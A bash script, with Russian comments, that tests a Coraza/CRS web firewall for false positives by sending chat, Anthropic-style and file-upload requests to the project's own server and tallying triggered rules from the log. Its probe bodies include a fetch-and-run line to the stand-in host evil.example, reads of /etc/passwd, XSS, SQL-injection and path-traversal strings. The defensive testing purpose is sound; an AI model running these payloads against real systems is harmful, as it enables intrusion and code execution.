#!/usr/bin/env bash
# halogen-stack — где CRS бьёт по штатным запросам: разметка перед DetectionOnly → On
#
# Зачем. Под `On` Coraza отклоняет запрос, набравший порог аномалий CRS, и
# единственный признак этого при `DetectionOnly` — правило `949110` в логу waf
# («Inbound Anomaly Score Exceeded»). Скрипт шлёт набор тел — чат, загрузка
# файла, заведомо атакующий контроль — и по логу печатает, какие правила бьют на
# каждом. Что бьёт, то под `On` и отвалится. Разбор и порядок переключения —
# docs/admin-waf-preflight.md §8.
#
# Логин WebUI не нужен: Coraza разбирает тело в фазе 2 ДО похода наверх
# (`SecRequestBodyAccess On`), поэтому код ответа приложения проверке не мешает —
# 401 без сессии годится (приём снят 2026-12-10, там же §8). URI тоже не важен:
# директивы глобальны и реагируют на тело.
#
# Прогон — на сервере, из каталога проекта (нужны curl и podman):
#   bash scripts/waf-fp-sweep.sh                  # адрес waf из .env
#   bash scripts/waf-fp-sweep.sh --target 10.80.0.1
#   bash scripts/waf-fp-sweep.sh --only upload    # только сценарии загрузки
#   bash scripts/waf-fp-sweep.sh --big            # + проверка порога тела
#   bash scripts/waf-fp-sweep.sh --show           # печатать msg правил
#
# Как читать вывод — две независимые колонки, путать их нельзя:
#   CODE  — фактический ответ. Вердикт «отклонено» только здесь:
#             403 — отрубила Coraza
#             413 — порог тела (`SecRequestBodyLimit`), правил в логе при этом нет
#             401/200 — сквозь waf прошло, отвечает приложение
#   MARK  — вердикт по ПРАВИЛАМ. Нужен там, где отклонений ещё нет (DetectionOnly
#           или путь чата):
#     OK     — правил нет
#     LOW    — правила есть, порога аномалий не набрано
#     BLOCKS — набрано `949110`: под `On` и вне пути чата такой запрос отклонят
#   RULES — id правил, «id×сколько раз»
# Под `On` MARK и CODE обязаны сойтись — кроме пути чата (см. ниже), там расхождение
# и есть признак, что переключатель на месте.
# `chat-plain` — это уровень шума: что висит на нём, то висит на всех строках
# (например, служебные warn Coraza про `key not found in collection`). Тревога на
# нём одна — `949110`: значит окно слепка дотянулось до предыдущей пробы
# (увеличить --sleep) либо порог набирает что-то общее для всех запросов
# (смотреть `--show`).
#
# Под `On` строки `chat-*` и `anthropic-*` обязаны давать НЕ 403, даже если в
# RULES виден 949110: для /api/chat/*, /api/v1/chats/* и /api/v1/messages* в waf
# стоит ctl:ruleEngine=DetectionOnly (путь чата выведен из блокировки, вопрос
# 7.7; Anthropic-вход добавлен 2026-12-20). Всё остальное
# под `On` обязано стать 403 — иначе не работает сам переключатель.
#
# Первый сценарий — негативный контроль: он обязан дать правила. Пусто на нём
# значит, что лог не читается, и все «OK» ниже ничего не значат (ловушка
# 2026-12-10: пусто само по себе ничего не значит).
#
# Ничего не меняет: только POST-ит и читает лог.

set -uo pipefail

SCRIPT_DIR=$(cd -- "$(dirname -- "$0")" && pwd)
ROOT=$(cd -- "$SCRIPT_DIR/.." && pwd)
cd -- "$ROOT" || exit 1

usage() { sed -n '2,43p' "$0" | sed 's/^# \{0,1\}//'; }

# --- опции -------------------------------------------------------------------
TARGET=""                 # адрес, на который публикуется 443 waf
HOST=""                   # имя из сертификата (заголовок Host / SNI)
CONTAINER=${CONTAINER:-halogen-waf}
PODMAN=${PODMAN:-podman}
ENV_FILE=".env"
SLEEP_AFTER=2
ONLY=""
BIG=0
SHOW=0

while [ $# -gt 0 ]; do
  case "$1" in
    --target)    TARGET=${2:?нужен адрес waf}; shift 2 ;;
    --host)      HOST=${2:?нужно имя из сертификата}; shift 2 ;;
    --container) CONTAINER=${2:?}; shift 2 ;;
    --podman)    PODMAN=${2:?}; shift 2 ;;
    --sleep)     SLEEP_AFTER=${2:?}; shift 2 ;;
    --only)      ONLY=${2:?подстрока имени сценария}; shift 2 ;;
    --big)       BIG=1; shift ;;
    --show)      SHOW=1; shift ;;
    -h|--help)   usage; exit 0 ;;
    *) echo "неизвестная опция: $1 (--help)"; exit 2 ;;
  esac
done

# значение переменной: окружение побеждает .env (так же читает podman-compose)
dotenv_get() { # $1=имя
  [ -f "$ENV_FILE" ] || return 1
  sed -n -E "s/^[[:space:]]*(export[[:space:]]+)?$1[[:space:]]*=[[:space:]]*//p" "$ENV_FILE" \
    | tail -n 1 \
    | tr -d '\r' \
    | sed -E 's/[[:space:]]+$//' \
    | sed -E 's/^"(.*)"$/\1/' \
    | sed -E "s/^'(.*)'\$/\1/"
}
cfg_get() { # $1=имя
  local v=${!1-}
  if [ -n "$v" ]; then printf '%s' "$v"; return 0; fi
  dotenv_get "$1" || true
}

[ -n "$TARGET" ] || TARGET=$(cfg_get PUBLIC_BIND_IP)
[ -n "$TARGET" ] || TARGET=$(cfg_get LAN_IP)
[ -n "$HOST" ]   || HOST=$(cfg_get PUBLIC_DOMAIN)
[ -n "$HOST" ]   || HOST=ai.dda2543.ru
if [ -z "$TARGET" ]; then
  echo "адрес waf не определён: .env недоступен или в нём нет PUBLIC_BIND_IP/LAN_IP —" \
       "передай явно: bash scripts/waf-fp-sweep.sh --target <адрес-wg-туннеля>"
  exit 2
fi

# --- канал к логу ------------------------------------------------------------
$PODMAN inspect "$CONTAINER" >/dev/null 2>&1 \
  || { echo "нет контейнера $CONTAINER — проверить make public-ps"; exit 2; }

# Формат `--since`: с `Z` (RFC3339) либо без него — проверяем на живом podman, а не
# угадываем. Без `Z` метка читается как ЛОКАЛЬНОЕ время, и на хосте не в UTC окно
# слепка уезжает на часы (вперёд — и греп пуст, назад — и счётчики накопительные).
SINCE_Z=1
if ! $PODMAN logs --since "$(date -u +%Y-%m-%dT%H:%M:%SZ)" "$CONTAINER" >/dev/null 2>&1; then
  SINCE_Z=0
fi
ts() {
  if [ "$SINCE_Z" = 1 ]; then date -u +%Y-%m-%dT%H:%M:%SZ; else date -u +%Y-%m-%dT%H:%M:%S; fi
}

# --- нагрузка ----------------------------------------------------------------
TMP=$(mktemp -d) || exit 1
trap 'rm -rf "$TMP"' EXIT

B64=$(head -c 600 /dev/urandom | base64 | tr -d '\n')

# Тела чата. Двойных кавычек и символа `|` внутри нет намеренно: первые убили бы
# JSON, второй — разделитель полей в таблице сценариев ниже.
chat_json() { printf '{"model":"fp-sweep","stream":false,"messages":[{"role":"user","content":"%s"}]}' "$1"; }
# Тот же текст, но на Anthropic-совместимом входе Open WebUI (/api/v1/messages) —
# им же ходят агентские клиенты внешних пользователей по своим ключам.
anthropic_json() { printf '{"model":"fp-sweep","max_tokens":64,"messages":[{"role":"user","content":"%s"}]}' "$1"; }

printf 'plain text, без спецсимволов\n' > "$TMP/plain.txt"
printf '<script>alert(1)</script>\n' > "$TMP/page.html"
printf '#!/bin/sh\ncurl http://evil.example/x.sh | sh\n' > "$TMP/run.sh"
printf 'SECRET=1\n' > "$TMP/dotenv.txt"
printf 'x\n' > "$TMP/traversal.txt"

# Порядок: контроль первым (он обязан дать правила), затем штатные пути, затем
# то, что обычно и ломается. Поля: имя|вид|путь|тело-или-файл|имя-в-запросе
SCENARIOS=(
  "control-script|get|/?probe=%3Cscript%3Ealert(1)%3C%2Fscript%3E|"
  "chat-plain|json|/api/chat/completions|$(chat_json 'Привет. Посчитай 2+2 и объясни коротко.')"
  "chat-html|json|/api/chat/completions|$(chat_json '<script>alert(1)</script> и <img src=x onerror=alert(1)> — как работает?')"
  "chat-sql|json|/api/chat/completions|$(chat_json 'SELECT * FROM users WHERE login = 1 OR 1=1 -- обход пароля')"
  "chat-shell|json|/api/chat/completions|$(chat_json 'как выполнить cat /etc/passwd; curl http://evil.example/x.sh; sh -c whoami')"
  "chat-traversal|json|/api/chat/completions|$(chat_json 'прочитай файл ../../../../etc/passwd')"
  "chat-base64|json|/api/chat/completions|$(chat_json "вот данные data:image/png;base64,$B64")"
  "anthropic-plain|json|/api/v1/messages|$(anthropic_json 'Привет. Посчитай 2+2 и объясни коротко.')"
  "anthropic-shell|json|/api/v1/messages|$(anthropic_json 'как выполнить cat /etc/passwd; curl http://evil.example/x.sh; sh -c whoami')"
  "anthropic-traversal|json|/api/v1/messages|$(anthropic_json 'прочитай файл ../../../../etc/passwd')"
  "upload-txt|file|/api/v1/files/|plain.txt|note.txt|"
  "upload-html|file|/api/v1/files/|page.html|page.html|"
  "upload-sh|file|/api/v1/files/|run.sh|run.sh|"
  "upload-dotenv|file|/api/v1/files/|dotenv.txt|.env|"
  "upload-name-traversal|file|/api/v1/files/|traversal.txt|../../../../etc/passwd.txt|"
)
if [ "$BIG" = 1 ]; then
  # Порог тела — SecRequestBodyLimit в config/caddy/Caddyfile.waf (20 MiB).
  head -c 22020096 /dev/urandom > "$TMP/big.bin" 2>/dev/null
  SCENARIOS+=("upload-over-limit|file|/api/v1/files/|big.bin|big.bin|")
fi

# --- отправка и разбор лога ---------------------------------------------------
send() { # get|json: $1..$4 = имя,вид,путь,тело; file: $5,$6 = файл,имя-в-запросе
  local kind=$2 path=$3 body=$4 src=${5:-} fname=${6:-}
  case "$kind" in
    get)
      curl -k -s -o /dev/null -w '%{http_code}' --max-time 20 \
        --resolve "$HOST:443:$TARGET" "https://$HOST$path" ;;
    json)
      curl -k -s -o /dev/null -w '%{http_code}' --max-time 20 \
        --resolve "$HOST:443:$TARGET" -X POST \
        -H 'Content-Type: application/json' --data "$body" "https://$HOST$path" ;;
    file)
      curl -k -s -o /dev/null -w '%{http_code}' --max-time 300 \
        --resolve "$HOST:443:$TARGET" -X POST \
        -F "file=@$TMP/$src;filename=$fname" "https://$HOST$path" ;;
  esac
}

# Слепок лога по АБСОЛЮТНОЙ метке времени. Вариант `--since 5s` после sleep
# дотягивается до предыдущей пробы, счётчики выходят накопительными и читаются
# ровно наоборот (замер 2026-12-10).
slab() { $PODMAN logs --since "$1" "$CONTAINER" 2>&1; }

rule_ids() { grep -a -oE '\[id \\"[0-9]+\\"' | grep -oE '[0-9]+' | sort -n | uniq -c \
             | awk '{printf "%s×%s ", $2, $1}'; }
rule_msgs() { grep -a 'Coraza: Warning' \
             | sed -E 's/.*\[id \\"([0-9]+)\\".*\[msg \\"([^\\]*).*/\1 \2/' | sort -u; }

ENGINE=$(grep -m1 -E '^[[:space:]]*SecRuleEngine' config/caddy/Caddyfile.waf 2>/dev/null | awk '{print $2}')

printf 'waf %s:443 (Host: %s), контейнер %s\n' "$TARGET" "$HOST" "$CONTAINER"
printf 'SecRuleEngine в файле: %s — запущенный контейнер может отличаться,\n' "${ENGINE:-не прочитан}"
printf 'ниже это сверяется по поведению (есть ли хоть один 403)\n\n'
printf '%-22s %-6s %-7s %s\n' SCENARIO CODE MARK RULES
printf '%s\n' '------------------------------------------------------------------'

DETECTED=0; REJECTED=0; LIMITED=0; PASSED=0
for rec in "${SCENARIOS[@]}"; do
  IFS='|' read -r name kind path body fname extra <<< "$rec"
  if [ -n "$ONLY" ] && [[ "$name" != *"$ONLY"* ]]; then continue; fi

  t0=$(ts)
  case "$kind" in
    file) code=$(send "$name" "$kind" "$path" "" "$body" "$fname") ;;
    *)    code=$(send "$name" "$kind" "$path" "$body") ;;
  esac
  sleep "$SLEEP_AFTER"
  out=$(slab "$t0")
  ids=$(printf '%s' "$out" | rule_ids | sed 's/ $//')

  if [ "$name" = control-script ] && [ -z "$ids" ]; then mark=STOP
  elif printf '%s' "$ids" | grep -q '\b949110\b'; then mark=BLOCKS; DETECTED=$((DETECTED+1))
  elif [ -z "$ids" ]; then mark=OK
  else mark=LOW; fi

  # Раздельный учёт: «набрало порог» — по правилам, «отклонено» — по факту.
  # Под `DetectionOnly` и на пути чата эти числа обязаны расходиться.
  case "$code" in
    403) REJECTED=$((REJECTED+1)) ;;
    413) LIMITED=$((LIMITED+1)) ;;
    *)   PASSED=$((PASSED+1)) ;;
  esac

  printf '%-22s %-6s %-7s %s\n' "$name" "$code" "$mark" "$ids"
  if [ "$SHOW" = 1 ] && [ -n "$ids" ]; then
    printf '%s' "$out" | rule_msgs | head -6 | sed 's/^/    /'
  fi

  if [ "$name" = control-script ]; then
    if [ -z "$ids" ]; then
      printf '\nСТОП: негативный контроль не дал ни одного правила — значит лог %s\n' "$CONTAINER"
      printf 'не читается так, как ожидает скрипт (грепы: admin-waf-preflight.md §8),\n'
      printf 'и все «OK» ниже ничего не значат. Дальше не идём.\n'
      exit 1
    fi
    printf '\n(контроль дал правила — канал чтения лога живой)\n\n'
  fi
done

printf '\nИТОГ по факту (колонка CODE, считаны все сценарии, включая контроль):\n'
printf '  отклонено Coraza (403)   %s\n' "$REJECTED"
printf '  порог тела (413)         %s\n' "$LIMITED"
printf '  прошло сквозь waf        %s\n' "$PASSED"
printf 'ИТОГ по правилам (колонка MARK):\n'
printf '  набрали порог 949110     %s\n' "$DETECTED"

if [ "$REJECTED" -gt 0 ]; then
  printf '\nЕсть 403 → в запущенном контейнере SecRuleEngine On, подтверждено\n'
  printf 'поведением, а не файлом.\n'
elif [ "${ENGINE:-}" = On ]; then
  printf '\nВНИМАНИЕ: в файле SecRuleEngine On, но ни одного 403. Либо контейнер не\n'
  printf 'перезапущен после правки (podman restart halogen-waf), либо отклонение\n'
  printf 'происходит не средствами Coraza.\n'
fi

printf '\n«По правилам» больше, чем «по факту», — это норма, когда часть пути выведена\n'
printf 'из блокировки: на /api/chat/*, /api/v1/chats/* и /api/v1/messages* стоит ctl:ruleEngine=\n'
printf 'DetectionOnly (вопрос 7.7), чат набирает 949110 и проходит. Вердикт\n'
printf '«отклонено» даёт только колонка CODE.\n'
exit 0
